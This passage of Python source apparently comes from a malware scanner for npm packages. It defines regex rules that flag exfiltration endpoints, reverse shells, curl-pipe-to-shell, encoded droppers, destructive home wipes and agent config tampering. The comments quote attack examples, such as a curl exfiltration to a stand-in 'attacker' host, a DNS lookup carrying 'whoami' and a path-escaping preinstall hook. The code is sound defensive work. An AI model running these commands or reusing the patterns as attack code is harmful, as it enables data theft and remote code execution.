    quote, value, name = found.group(2), found.group(3), found.group(4)
    if name is not None:
        constant = _literal_constant(content, name)
        if constant is None:
            return ""
        quote, value = constant
    if quote == "`" and "${" in value:
        return f"path appended {_RUNTIME}"
    if value.startswith("/") and _PATH_START.match(value, 1):
        return "path appended"
    return ""


def _host_option(content: str, host_start: int, host_end: int) -> str:
    """Is the bare host string the value of `hostname`, `host` or `servername` in the request options (directly, or through a constant in the same file, one hop)?

    If so, the shape name ("request destination (host option)", with "path attached" added depending on the adjacent `path`).
    If the constant goes not into an option but into the `Host:` header of hand-written request text (`Host: ${name}` or
    `'Host: ' + name`), "request destination (Host header)".
    """

    if host_start == 0 or content[host_start - 1] not in _QUOTES:
        return ""
    closing = _HOST_VALUE_END.match(content, host_end)
    if closing is None or closing.group(1) != content[host_start - 1]:
        return ""
    window = content[max(0, host_start - 1 - 120) : host_start - 1]
    if _HOST_OPTION_KEY.search(window):
        key_at = host_start
    else:
        target = _NAME_TARGET.search(window)
        if target is None:
            return ""
        name = re.escape(target.group(1))
        use = re.search(
            rf"""(?<![\w$.])(['"]?)(?:hostname|host|servername)\1\s*:\s*{name}(?![\w$])"""
            + (
                rf"|[{{,]\s*{name}\s*(?=[,}}])"
                if target.group(1) in ("host", "hostname", "servername")
                else ""
            ),
            content,
        )
        if use is None:
            header = re.search(
                rf"""(?i:host):[ \t]*(?:\$\{{\s*{name}\s*\}}|['"`]\s*\+\s*{name}(?![\w$]))""",
                content,
            )
            return _HOST_HEADER if header is not None else ""
        key_at = use.end()
    path = _path_option_shape(_object_around(content, key_at), content)
    return ", ".join(part for part in (_HOST_OPTION, path) if part)


def _collector_address_grade(content: str, match: re.Match[str]) -> SiteGrade:
    """Decides by shape whether a collection-service domain match can be an address that receives data. It does not check whether the domain is used in a call."""

    start, end = match.span()
    before = _HOST_BEFORE.search(content, max(0, start - 253), start)
    after = _HOST_AFTER.match(content, end)
    left = before.group(0) if before else ""
    right = after.group(0).rstrip(".") if after else ""
    host_start = start - len(left)
    labels = [
        label
        for label in f"{left}{match.group(0)}{right}".split(".")[:-2]
        if len(label) > 1 and "*" not in label and label.lower() not in _NON_ID_LABELS
    ]
    ids = [label for label in labels if not _PLACEHOLDER_LABEL.fullmatch(label)]
    # The first label slot ended with something that is not host text (`${id}`, `<id>`, a
    # join).
    edge = left.startswith(".")
    placeholder = len(ids) < len(labels) or (
        edge
        and _PLACEHOLDER_BRACKETS.search(content, max(0, host_start - 65), host_start) is not None
    )
    label = ""
    if ids:
        label = "subdomain appended"
    elif edge and _runtime_label(content, host_start):
        label = f"subdomain appended {_RUNTIME}"
    path = _address_path(content, host_start, end + len(right))
    if label == "subdomain appended" and path == "path appended":
        shape = "subdomain and path appended"
    else:
        shape = ", ".join(part for part in (label, path) if part)
    # If a bare host goes into the host slot of request options, a request is made to that
    # domain. A placeholder label is treated as an example.
    if not path and not placeholder:
        option = _host_option(content, host_start, end + len(right))
        shape = ", ".join(part for part in (label, option) if part)
    if shape:
        return SiteGrade(f"OOB interaction / webhook collection service address ({shape})")
    return _COLLECTOR_PLACEHOLDER if placeholder else _COLLECTOR_BARE


# The boundary between commands in a shell command: a new command starts after this character.
_SHELL_COMMAND_BOUNDARY = re.compile(r"[;&|()`\n]|\$\(")
# What can come before a command name: a variable assignment, or a prefix word that runs another
# command and its options.
_SHELL_PREFIX_WORDS = frozenset({"sudo", "env", "nohup", "exec", "command", "time"})
_SHELL_ASSIGNMENT = re.compile(r"[A-Za-z_]\w*=\S*")
# A command that connects to a host given as an argument.
_NETWORK_COMMANDS = frozenset(
    {"curl", "wget", "nc", "ncat", "netcat", "socat", "telnet"}
    | {"ping", "nslookup", "dig", "host"}
)
_COLLECTOR_COMMAND = "request destination (command argument)"


def _network_command_argument(command: str, position: int) -> bool:
    """Is `position` an argument site of a single shell command, and is that command a network command?"""

    start = 0
    for boundary in _SHELL_COMMAND_BOUNDARY.finditer(command, 0, position):
        start = boundary.end()
    before = command[start:position]
    words = before.split()
    for index, word in enumerate(words):
        if _SHELL_ASSIGNMENT.fullmatch(word) or word in _SHELL_PREFIX_WORDS:
            continue
        if word.startswith("-") and index and words[index - 1] in _SHELL_PREFIX_WORDS:
            continue
        # The domain is an argument of the command only if there is whitespace after the
        # command name.
        argument = index < len(words) - 1 or before[-1:].isspace()
        return argument and word.rsplit("/", 1)[-1] in _NETWORK_COMMANDS
    return False


def collector_command_grade(
    command: str, pattern: Pattern
) -> tuple[re.Match[str], SiteGrade] | None:
    """In an install hook shell command, is the collection-service domain an argument of a network command?

    Even if the shape is not a receiving address (a bare domain, or an id after `#`), the command still connects to the domain.
    We cannot know whether the received id goes to the server, so it is recorded at second-stage review level (`high`), not as confirmed exfiltration.
    """

    if pattern.match is None:
        return None
    for match in pattern.match.finditer(command):
        lowered = _collector_address_grade(command, match).lowered or _text_doc_site(
            command, match.start(), match.end()
        )
        if lowered and _network_command_argument(command, match.start()):
            return match, SiteGrade(
                f"{pattern.description}({_COLLECTOR_COMMAND})",
                severity=SignalSeverity.HIGH,
            )
    return None


# Example phrases that precede an address inside a string.
_EXAMPLE_WORDS = re.compile(
    "(?i)(?:\\be\\.g\\.|\\beg[.,:]|\\bi\\.e\\.|\\bexamples?\\b|\\bfor instance\\b|\\bsuch as\\b)"
)
# Is the string a help-text value? Judged by the character just before the opening quote. Keys
# such as `help:`, `help=` (argparse) and
# `description:` (including array elements), and the description argument of CLI helpers (for
# example the second argument of `.option('--x <v>', 'description')`).
_HELP_BEFORE_STRING = re.compile(
    r"(?:\b(?:help|description|desc|describe|usage|hint|hints|placeholder|example|examples|epilog"
    r"|suggestion|suggestions|solution|solutions|tip|tips|instruction|instructions)"
    r"\s*[:=]\s*(?:\[\s*(?:(?:\"[^\"\n]*\"|'[^'\n]*')\s*,\s*)*)?"
    r"|\.(?:option|requiredOption|describe|usage|example|epilog|addHelpText|description|command)"
    r"\s*\((?:[^()]*?,)?\s*)\Z"
)
# Arguments of error and console output: text shown to people.
_MESSAGE_BEFORE_STRING = re.compile(
    r"(?:\bnew\s+[A-Za-z_$][\w$]*Error\s*\(\s*|\bthrow\s+"
    r"|\bconsole\s*\.\s*(?:log|error|warn|info|debug|trace)\s*\((?:[^()]*?,)?\s*)\Z"
)
# Arguments of shell `echo` and `printf` and Python `print`: text to be printed (only in shell and
# Python text).
_PRINT_BEFORE_STRING = re.compile(
    r"(?:(?:^|[;&|(]|\s)(?:echo|printf)(?:\s+-[A-Za-z]+)*\s+|\bprint\s*\(\s*)\Z"
)
# Guidance text: text that tells people how to install or run something.
_GUIDE_WORDS = re.compile(
    r"(?i)\b(?:install(?:\s+(?:it|this|me))?\s+(?:with|via|using|by(?:\s+running)?)\b"
    r"|to\s+install\b|(?:install|run|usage)\s*:)"
)
# Markdown document template: a code fence (including `\``` inside the template) or a heading at
# the start of a line.
_MARKDOWN_MARKS = re.compile(r"(?:\\?`){3}|(?:^|\n|\\n)#{1,6}[ \t]")
# Is the printed text piped back into a shell (`echo "…" | sh`)? If so it is a command, not a
# notice.
_PIPED_TO_SHELL = re.compile(r"[ \t]*\|[ \t]*(?:sudo[ \t]+)?(?:ba|z|d|k)?sh\b")
# Is the output sent elsewhere (a pipe, a file, `file=`)? Then it is not treated as text shown to
# people.
_OUTPUT_ELSEWHERE = re.compile(r"[^\n]*?(?:\||>|\bfile\s*=)")
# Is the print command inside a command substitution or `eval`? Then the output becomes a command
# again.
_SUBSTITUTED = re.compile(r"\$\(|`|\beval\b|\bexec\b")
# The `help=` argument of a Python CLI helper (`parser.add_argument('--x', help='…')`).
_TEXT_HELP_ARGUMENT = re.compile(
    r"\b(?:add_argument|add_option|option|argument)\s*\([^\n]*\bhelp\s*=\s*\Z"
)


def _line_quote_state(content: str, start: int) -> tuple[bool, str | None, int]:
    """Scan the part before `start` on the same line in shell and Python style, returning (inside a comment?, open quote, position of that quote).

    A `#` after whitespace (or at the line start) outside quotes is a comment. The quote position is an offset in the original text.
    """

    line_start = content.rfind("\n", 0, start) + 1
    quote = None
    quote_start = 0
    escaped = False
    for index in range(line_start, start):
        char = content[index]
        if quote is not None:
            if escaped:
                escaped = False
            elif char == "\\":
                escaped = True
            elif char == quote:
                quote = None
        elif char in "'\"`":
            quote, quote_start = char, index
        elif char == "#" and (index == line_start or content[index - 1].isspace()):
            return True, None, 0
    return False, quote, quote_start


def _closing_quote(content: str, quote_start: int) -> int:
    """The site that closes the quote at `quote_start`. If not found on the same line, the end of the line."""

    quote = content[quote_start]
    index = quote_start + 1
    while index < len(content):
        char = content[index]
        if char == "\\":
            index += 2
            continue
        if char == quote or (char == "\n" and quote != "`"):
            return index
        index += 1
    return len(content)


def _doc_string(content: str, quote_start: int, start: int) -> bool:
    """In JS, does the string opened at `quote_start` look like help, notice or output text? `start` is the match site.

    Only the shape is checked. Whether the value is actually used for execution or sending is checked separately by the caller (`npm_jsast.string_value_use`).
    """

    line_start = content.rfind("\n", 0, quote_start) + 1
    opening = content[line_start:quote_start]
    inside = content[quote_start + 1 : start]
    return bool(
        _HELP_BEFORE_STRING.search(opening)
        or _MESSAGE_BEFORE_STRING.search(opening)
        or _EXAMPLE_WORDS.search(inside)
        or _GUIDE_WORDS.search(inside)
        or _MARKDOWN_MARKS.search(inside)
    )


def _text_doc_site(content: str, start: int, end: int) -> bool:
    """In shell and Python text, is the match `start`~`end` inside an output string on the same line (`echo`, `printf`, `print`) or inside a CLI helper
    `help=` argument?

    This is text where we cannot trace where the value is used, so only sites with a fixed use are checked. A notice stored in a variable
    could be run with `eval`, so it is not checked. If the output goes to a pipe or file, or is printed inside a command substitution, it is not a data site.
    """

    comment, quote, quote_start = _line_quote_state(content, start)
    if comment or quote is None:
        return False
    closing = _closing_quote(content, quote_start)
    if end > closing or _PIPED_TO_SHELL.match(content, closing + 1):
        return False
    opening = content[content.rfind("\n", 0, quote_start) + 1 : quote_start]
    if _EXEC_BEFORE_STRING.search(opening):
        return False
    if _TEXT_HELP_ARGUMENT.search(opening):
        return True
    return bool(
        _PRINT_BEFORE_STRING.search(opening)
        and not _SUBSTITUTED.search(opening)
        and not _OUTPUT_ELSEWHERE.match(content, closing + 1)
    )


PATTERNS: tuple[Pattern, ...] = (
    # ──────────────────────────────────────────────────────────
    # exfil: exfiltration destinations
    # ──────────────────────────────────────────────────────────
    Pattern(
        id="webhook-bin",
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.9,
        mitre=("T1567.002",),
        ioc=IocType.DOMAIN,
        # OOB interaction services have a random subdomain + fixed parent domain
        # structure,
        # so they never overlap with benign packages.
        match=_words("webhook-bin"),
        # If the domain appears only by name in a blocklist, regex or data file, it is not
        # an address being contacted.
        # Only addresses with a subdomain label or a path keep their grade; the rest are
        # lowered but kept.
        site_grade=_collector_address_grade,
        # Lower the grade when the text looks like a receiving address but sits in a help
        # or example string.
        data_sites=_DOC_ONLY,
        description="OOB interaction / webhook collection service address",
    ),
    Pattern(
        id="telegram-exfil",
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1567.002",),
        ioc=IocType.URL,
        # `t.me/<channel>` is **a link for people to view** -- commonly used to point to a
        # support channel.
        # Exfiltration goes through the bot API endpoint
        # (`api.telegram.org/bot<token>/sendMessage`).
        # An occurrence of only `t.me` produces no detection and only false positives --
        # banners like `console.log('Support: https://t.me/...')` get caught.
        match=_words("telegram-exfil"),
        # For an attacker to choose the receiving bot, the token must be written in the
        # code. If the token comes from
        # an environment variable, an argument or a config, the bot belongs to the user,
        # so the grade is lowered.
        keeps_grade_with=_TELEGRAM_BOT_TOKEN,
        description="Telegram bot API (commonly used as an exfiltration channel)",
    ),
    Pattern(
        id="telegram-exfil-split",
        # The rule above only looks at text where the host and the bot path are
        # **adjacent**. The options object of `https.request`
        # splits them into fields: `{ hostname: 'api.telegram.org', path:
        # `/bot${TOKEN}/sendMessage` }`.
        # This is ordinary Node usage, and legitimate bot libraries use the same shape at
        # runtime, so it is not
        # promoted outside the install context. The adjacent form belongs to the rule
        # above, so it is excluded here.
        # File download addresses (`api.telegram.org/file/bot<token>/<path>`) fetch data,
        # so they are excluded.
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.8,
        mitre=("T1567.002",),
        all_of=(
            re.compile(r"api\.telegram\.org(?!/bot|/file/bot)"),
            # Shapes where a token follows `/bot`: digits, template or format
            # substitution, string concatenation.
            re.compile(r"""(?<!/file)/bot(?:\d|\$\{|\{|['"`]\s*\+|\s*\+)"""),
        ),
        # Code that builds the same request sits within one screen. Do not pair it with
        # notice text far away.
        within=400,
        keeps_grade_with=_TELEGRAM_BOT_TOKEN,
        description="Telegram bot API: host and bot path written separately",
    ),
    Pattern(
        id="cloudflare-workers-endpoint",
        # The tier is kept outside install context as well. The benign firing rate outside
        # context is low.
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        # Benign services also use workers.dev, so it is hard to be certain on its own.
        # It is a subdomain issued instantly for free, so it is also common as attacker
        # infrastructure.
        confidence=0.5,
        mitre=("T1567.002",),
        ioc=IocType.DOMAIN,
        match=_words("cloudflare-workers-endpoint"),
        data_sites=_DOC_ONLY,
        description=(
            "Cloudflare Workers endpoint (free to obtain, so often used as an exfiltration destination)"
        ),
    ),
    Pattern(
        id="discord-webhook",
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.9,
        mitre=("T1567.002",),
        ioc=IocType.URL,
        match=_words("discord-webhook"),
        data_sites=_DOC_ONLY,
        description="Data sent to a Discord or Slack webhook",
    ),
    Pattern(
        id="http-to-public-ip",
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        confidence=0.75,
        mitre=("T1567",),
        ioc=IocType.IP,
        match=re.compile(r"https?://(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?"),
        # Private and loopback ranges are local development servers, public DNS resolvers
        # are connectivity checks, and ranges reserved for documentation are examples, so
        # they are benign.
        reject=lambda text: (
            _PRIVATE_IP.search(text) is not None
            or _CONNECTIVITY_CHECK_IP.match(text) is not None
            or _DOCUMENTATION_IP.match(text) is not None
        ),
        # Lower addresses inside input placeholders, help text and notice strings.
        # Addresses inside constants and lists stay as they are,
        # because malware also keeps C2 addresses in constants and lists and requests
        # them.
        data_sites=_DOC_ONLY,
        description="HTTP communication to a raw public IP address (direct connection without a domain)",
    ),
    Pattern(
        id="pastebin-domain",
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        confidence=0.8,
        mitre=("T1567.002",),
        ioc=IocType.DOMAIN,
        match=_words("pastebin-domain"),
        data_sites=_DOC_ONLY,
        description="Pastebin or temporary file sharing service (payload hosting or exfiltration channel)",
    ),
    Pattern(
        id="public-github-push",
        string_needs_sink=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        # The ownership of the destination repo is needed to discriminate. Benign release
        # scripts also use git push, so the rule alone cannot be confident and confidence
        # is set low.
        confidence=0.4,
        mitre=("T1567.002",),
        ioc=IocType.URL,
        match=_words("public-github-push"),
        data_sites=_DOC_ONLY,
        description=(
            "GitHub repository creation or push (may be an exfiltration path that uploads stolen data to a public repository)"
        ),
    ),
    Pattern(
        id="dns-tunneling",
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        confidence=0.45,
        mitre=("T1071.004",),
        all_of=(
            re.compile(
                r"""require\(\s{0,32}['"](?:node:)?dns(?:/promises)?['"]\s{0,32}\)|"""
                r"""from\s+['"](?:node:)?dns(?:/promises)?['"]|dns/promises"""
            ),
            # `\.resolve(` also matches `Promise.resolve(` and `path.resolve(`.
            # A bundled CLI always has them, so left as is it would always fire.
            re.compile(r"(?<!Promise)(?<!path)\.resolve[A-Za-z]*\s*\(|\.lookup\s*\("),
        ),
        # A local helper can separate the module binding and query. Keep this
        # bounded and retain the existing runtime-to-context downgrade: ordinary
        # library DNS usage is not by itself evidence of exfiltration.
        within=2000,
        description="Possible data exfiltration through DNS queries",
    ),
    Pattern(
        id="env-dump",
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.75,
        mitre=("T1552.001",),
        # Reading environment variables **selectively** is normal, but serializing them
        # wholesale is preparation for exfiltration.
        # Rare in benign packages.
        # One exclusion: the bundled `debug` library uses
        # `Object.keys(process.env).filter(k => /^debug_/i.test(k))`
        # to collect only `DEBUG_*` settings.
        # The prefix is pinned to exactly `debug_` -- a filter that collects only secrets,
        # such as `/^AWS_/`, must still be caught.
        match=re.compile(
            _ENV_STRINGIFY + r"""|Object\.(?:keys|entries|assign)\(\s*process\.env\s*\)"""
            r"""(?!\s*\.filter\(\s*(?:function\s*\(\s*[\w$]+\s*\)|\(?\s*[\w$]+\s*\)?\s*=>)"""
            r"""\s*\{?\s*(?:return\s*)?/\^debug_/i\.test\()"""
        ),
        description="Serializes the entire environment (collects everything, not a selection)",
    ),
    Pattern(
        id="http-module-exfil",
        escalates_outside_install=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        confidence=0.8,
        mitre=("T1071.001", "T1567"),
        # Typical of the crossenv family. It does not use a URL literal; it brings in the
        # module with `require('http')`,
        # puts the destination in a variable and sends with `http.request(options)`. So
        # `outbound-http-request` (fetch, axios, URL literals) missed all of it.
        #
        # A module call alone cannot be told from benign code, so it is considered **only
        # together with collection traces**:
        # serializing the whole environment, or a base64 **encode** wrapped right before
        # exfiltration
        # (looking only at the decode direction would miss it).
        #
        # The request call itself is rare in benign packages.
        all_of=(
            re.compile(
                r"""require\(\s*['"](?:node:)?https?['"]\s*\)"""
                r"""[\s\S]{0,2000}?\.\s*(?:request|get)\s*\("""
            ),
            re.compile(_ENV_STRINGIFY + r"""|\.toString\(\s*['"]base64['"]\s*\)"""),
        ),
        within=2000,
        description="Sends collected values by requesting directly through the http module (exfiltration without a URL literal)",
    ),
    Pattern(
        id="shell-dns-exfil",
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        confidence=0.8,
        mitre=("T1071.004",),
        # The form `nslookup $(whoami).attacker.tld`. The lookup itself becomes the data
        # transfer.
        # `dns-tunneling` looks only at node's dns module, so this rule handles the shell
        # tool path.
        #
        # **It must require a shell command position.** `dig` and `host` are words far too
        # common in JS, so
        # left alone every template string such as `host ${cfg.host}` would match --
        # looking only at hook strings
        # it is rare, but reading the library body too makes it pour out of benign
        # packages.
        # ⚠️ Whitespace is counted **with a bounded length** (not `\s*`). The lexer masks
        # comments and strings with
        # spaces of the same length, so the masked copy has long runs of whitespace. There
        # `\s*` swallows the whole run and then gives back one character at a time,
        # blowing up to O(N²).
        # Excluding newlines is also right semantically. The trailing `[^\n]{0,80}`
        # already assumes the same line.
        match=re.compile(
            r"""(?:^|[;&|"']|&&|\|\||\$\(|`)[ \t]{0,8}(?:nslookup|dig|host)[ \t]{1,8}"""
            r"""[^\n]{0,80}(?:\$\(|\$\{|`)""",
            re.MULTILINE,
        ),
        description="Shell DNS tool lookup that carries a value (exfiltration through DNS)",
    ),
    Pattern(
        id="install-script-remote-fetch",
        string_needs_sink=True,
        tier=SignalTier.EXFIL,
        severity=SignalSeverity.HIGH,
        # curl/wget to an arbitrary external host in the install stage. Benign packages
        # also download binaries, but usually with the https module inside JS or from a
        # known distribution host (see reject below).
        confidence=0.6,
        mitre=("T1105",),
        ioc=IocType.URL,
        match=re.compile(r"""\b(curl|wget)\b[^\n]{0,200}?(https?://[^\s"'`]+)"""),
        reject=lambda text: _TRUSTED_FETCH_HOSTS.search(text) is not None,
        data_sites=_DOC_OR_COMMENT,
        description="Install script calls an external URL with curl/wget",
    ),
    # ──────────────────────────────────────────────────────────
    # high_confidence: rare, but almost certain when it fires
    # ──────────────────────────────────────────────────────────
    Pattern(
        id="curl-pipe-bash",
        string_needs_sink=True,
        # The same command in runtime code also runs the remote script as is when it is
        # required. The benign
        # occurrence rate outside install is low, so the grade is not lowered.
        escalates_outside_install=True,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.9,
        mitre=("T1059.004", "T1105"),
        match=re.compile(r"\b(curl|wget)\b[^|;&\n]{0,200}\|\s*(sudo\s+)?(ba|z|d)?sh\b"),
        # Matches aimed at an official installer endpoint are dropped. This rule is a tier
        # that issues
        # **confirming verdicts**, so the cost of one false positive is high.
        reject=lambda text: _OFFICIAL_INSTALLER_HOSTS.search(text) is not None,
        # A regex literal too. A security tool's detector lists `curl|wget|bash` in a
        # pattern; a regex never runs, so that alone is not evidence.
        data_sites=_DOC_OR_COMMENT | {SiteClass.REGEX},
        description="Downloads a remote script and runs it directly in a shell (clear remote code execution pattern)",
    ),
    Pattern(
        id="shell-substitution-exfil",
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1059.004", "T1567"),
        # Catches both forms.
        # ① curl -F ping="$(ping -w 3 target)" http://attacker/
        # ② https://example.invalid/`hostname``pwd``id`
        # -- the URL itself is the install command and there is no curl, so ① alone would
        # miss it.
        match=re.compile(
            r"""\b(curl|wget)\b[^\n]{0,200}([$`]\(|`[^`\n]+`)|"""
            r"""https?://[^\s"']{0,120}(`[^`\n]+`|\$\([^)\n]+\))"""
        ),
        # Official distribution infrastructure cannot be an exfiltration destination.
        # Example:
        # legitimate code that queries the registry with a template literal, such as
        # `https://registry.npmjs.org/${encodeURIComponent(...)}`, can be caught by this
        # rule, and since the tier is
        # high_confidence it can **confirm a verdict on its own**.
        # `install-script-remote-fetch` already does the same thing with the same list.
        # Loopback and private ranges are excluded too -- they cannot be exfiltration
        # destinations.
        reject=lambda text: (
            _TRUSTED_FETCH_HOSTS.search(text) is not None
            or _LOOPBACK_TARGET.match(text) is not None
            or _only_implausible_backticks(text)
        ),
        description="Sends shell command output to an external URL",
    ),
    Pattern(
        id="destructive-home-wipe",
        scored=False,
        javascript_only=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.HIGH,
        confidence=0.6,
        mitre=("T1485",),
        # Recursive deletion of home and config directories. To tell it apart from cleanup
        # of the package's own temporary paths (relative paths, node_modules),
        # a reference to the home or system root and `recursive:true` are checked together
        # in the same window.
        all_of=(
            re.compile(r"\b(?:fs\.)?(?:promises\.)?rm(?:Sync)?\s*\("),
            re.compile(r"recursive\s*:\s*true"),
            re.compile(
                r"\bos\.homedir\s*\(\)|\bhomedir\s*\(\)|process\.env\.(?:HOME|USERPROFILE)\b"
            ),
        ),
        within=200,
        description="Recursively deletes the home or config directory. Dead-man switch / destructive behavior",
    ),
    Pattern(
        id="install-path-escape",
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.8,
        mitre=("T1059.004",),
        # Case:
        # "preinstall": "pwd > /tmp/asda;sh ../../../public/uploads/1.sh"
        #
        # Looking only at `../../../` also catches ordinary relative paths in file
        # contents.
        # It has to be narrowed to cases run as a shell command or written with a redirect
        # to gain discriminating power.
        match=re.compile(
            r"\b(sh|bash|zsh|cp|mv|rm|cat|chmod|node|python3?)\s+[^\n]{0,80}(\.\.[\\/]){3,}|"
            r">\s*(\.\.[\\/]){3,}"
        ),
        description="Runs or overwrites files outside the package on the install path",
    ),
    Pattern(
        id="numeric-array-payload",
        string_needs_sink=False,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.75,
        mitre=("T1027", "T1059.007"),
        # `encoded-payload-execution` finds an encoded blob as a **string literal**
        # (base64/hex), and
        # `charcode-string-assembly` finds `String.fromCharCode(literal, literal, ...)`.
        # Neither sees a payload carried as a **numeric array literal**:
        #
        # try{eval(function(s,n){...ROT substitution...}([40,100,118,98,113,102,...]))}
        #
        # If another rule emits only `eval-dynamic` (context), it can pass as benign.
        #
        # It requires 100 or more elements to separate it from legitimate lookup tables
        # (CRC, font metrics, opcode tables).
        # Those are large too, but **they are not in the same place as an execution call**
        # -- so `within` is the axis.
        all_of=(
            re.compile(_DYNAMIC_EXEC_CALL),
            re.compile(r"\[\s*\d{1,5}\s*(?:,\s*\d{1,5}\s*){99,}"),
        ),
        # If the window is narrow, the array itself exceeds the window: 100 numbers take
        # more than 400 characters.
        within=2000,
        description="Immediately decodes and runs a payload carried as a number array (dropper that avoids string encoding)",
    ),
    Pattern(
        id="encoded-payload-execution",
        # The tier is kept outside install context as well. The benign firing rate outside
        # context is low.
        escalates_outside_install=True,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.8,
        mitre=("T1027", "T1059.007"),
        # A typical dropper that decodes an encoded blob and runs it.
        # The individual elements (eval, base64 literal) are each in the context tier and
        # do not raise
        # a verdict alone,
        # but when they appear together they stand as a separate technique.
        all_of=(
            re.compile(_DYNAMIC_EXEC_CALL),
            re.compile(
                f"{_LONG_BASE64_LITERAL}|{_LONG_HEX_LITERAL}|"
                r"""Buffer\.from\([^)]{0,120}['"](base64|hex)['"]"""
            ),
        ),
        # A dropper needs the decode target and the execution to be in **the same place**.
        # If coexistence anywhere in the file were enough,
        # bundlers would all be caught -- bundler output can have `new Function(` (code
        # generation) and
        # `Buffer.from(x,"base64")` (source map) in the same file.
        within=300,
        description="Decodes and runs an encoded payload (dropper pattern)",
    ),
    Pattern(
        id="powershell-encoded-command",
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        confidence=0.75,
        escalates_outside_install=True,
        string_needs_sink=True,
        match=_POWERSHELL_ENCODED,
        reject=_invalid_encoded_powershell,
        mitre=("T1059.001", "T1027"),
        description="PowerShell encoded command execution (suggests hidden content, not confirmed malicious)",
    ),
    Pattern(
        id="install-time-package-install",
        string_needs_sink=True,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.HIGH,
        confidence=0.7,
        mitre=("T1105",),
        # Installs a package again inside an install hook -- a form that pulls in payload
        # dependencies at runtime.
        # Example: "preinstall": "npm install some-package && node main.js"
        match=re.compile(r"\b(npm|pnpm|yarn)\s+(install|add|i)\s+[a-z@][^\s]*"),
        description="Installs additional packages inside an install script",
    ),
    Pattern(
        id="reverse-shell",
        escalates_outside_install=True,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1059.004",),
        # A port check that opens `/dev/tcp` does not connect shell input and output to a
        # socket.
        # socat looks only at an `exec:` address or the word `exec`. The `executable` in
        # an error message does not count.
        match=re.compile(
            r"\b(?:ba)?sh\s+-i\b[^\n;]{0,120}/dev/tcp/|"
            r"\bnc\s+-[a-z]*e\b|socat\b[^\n]{0,80}exec\b"
        ),
        # The command shape is written out verbatim in the descriptions, blocklists and
        # detection regexes of security tools.
        data_sites=LOWERS_IN_DATA,
        description="Reverse shell pattern",
    ),
    Pattern(
        id="shell-tcp-connect",
        string_needs_sink=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.HIGH,
        confidence=0.75,
        mitre=("T1095",),
        match=re.compile(r"/dev/tcp/(?!127\.0\.0\.1/|localhost/|::1/|\[::1\]/)[^/\s]+/\d{1,5}\b"),
        description="Shell TCP connection attempt (no reverse shell I/O connection confirmed)",
    ),
    Pattern(
        id="node-native-reverse-shell",
        javascript_only=True,
        escalates_outside_install=True,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.9,
        mitre=("T1059.004",),
        # A Node.js native reverse shell does not use the shell's `/dev/tcp` or `nc -e`
        # syntax.
        # It fires only when a socket, a real shell process and stdin/stdout pipes are
        # connected close together.
        # The first expression is a shell **string**, so `string_needs_sink` checks that
        # it is a spawn argument.
        all_of=(
            re.compile(r"['\"](?:/(?:usr/)?bin/)?(?:ba|da|k|z)?sh['\"]"),
            re.compile(_NATIVE_SOCKET_CONNECT),
            re.compile(
                r"(?:\.pipe\s*\([\s\S]{0,240}?\.stdin\b|"
                r"\.(?:stdout|stderr)\s*\.\s*pipe\s*\()"
            ),
        ),
        # Even in the same window with strings masked, the call and pipe structure must
        # remain as real code.
        code_all_of=(
            re.compile(_NATIVE_SOCKET_CONNECT),
            re.compile(r"\bspawn(?:Sync)?\s*\("),
            re.compile(
                r"(?:\.pipe\s*\([\s\S]{0,240}?\.stdin\b|"
                r"\.(?:stdout|stderr)\s*\.\s*pipe\s*\()"
            ),
        ),
        within=2000,
        string_needs_sink=True,
        description="Native reverse shell that connects a Node.js socket to a shell process's standard I/O",
    ),
    Pattern(
        id="install-path-npm-publish",
        # It is not `high_confidence`: **it has no discriminating power.**
        # Benign packages fire at about the same rate as malicious ones.
        # The string `npm publish` is common in release scripts, documentation and CI
        # config.
        # Confirming on this rule alone wrongly confirms benign tools as malicious.
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.85,
        mitre=("T1195.002",),
        # A benign package has no reason to republish other packages from the user's
        # machine (Shai-Hulud-family worm propagation). Worm propagation is caught
        # separately by the combination of `install-path-escape` and `reads-npmrc`.
        match=re.compile(r"\b(npm|pnpm|yarn)\s+publish\b|npm\.publish\s*\("),
        description="Calls npm publish on the install path (worm self-propagation pattern)",
    ),
    Pattern(
        id="claude-agent-config-injection",
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.75,
        mitre=("T1546",),
        # Writing, not reading, is what discriminates.
        # A benign package has no reason to modify the user's agent settings.
        # The path is often split into arguments, as in path.join(homedir(), ".claude",
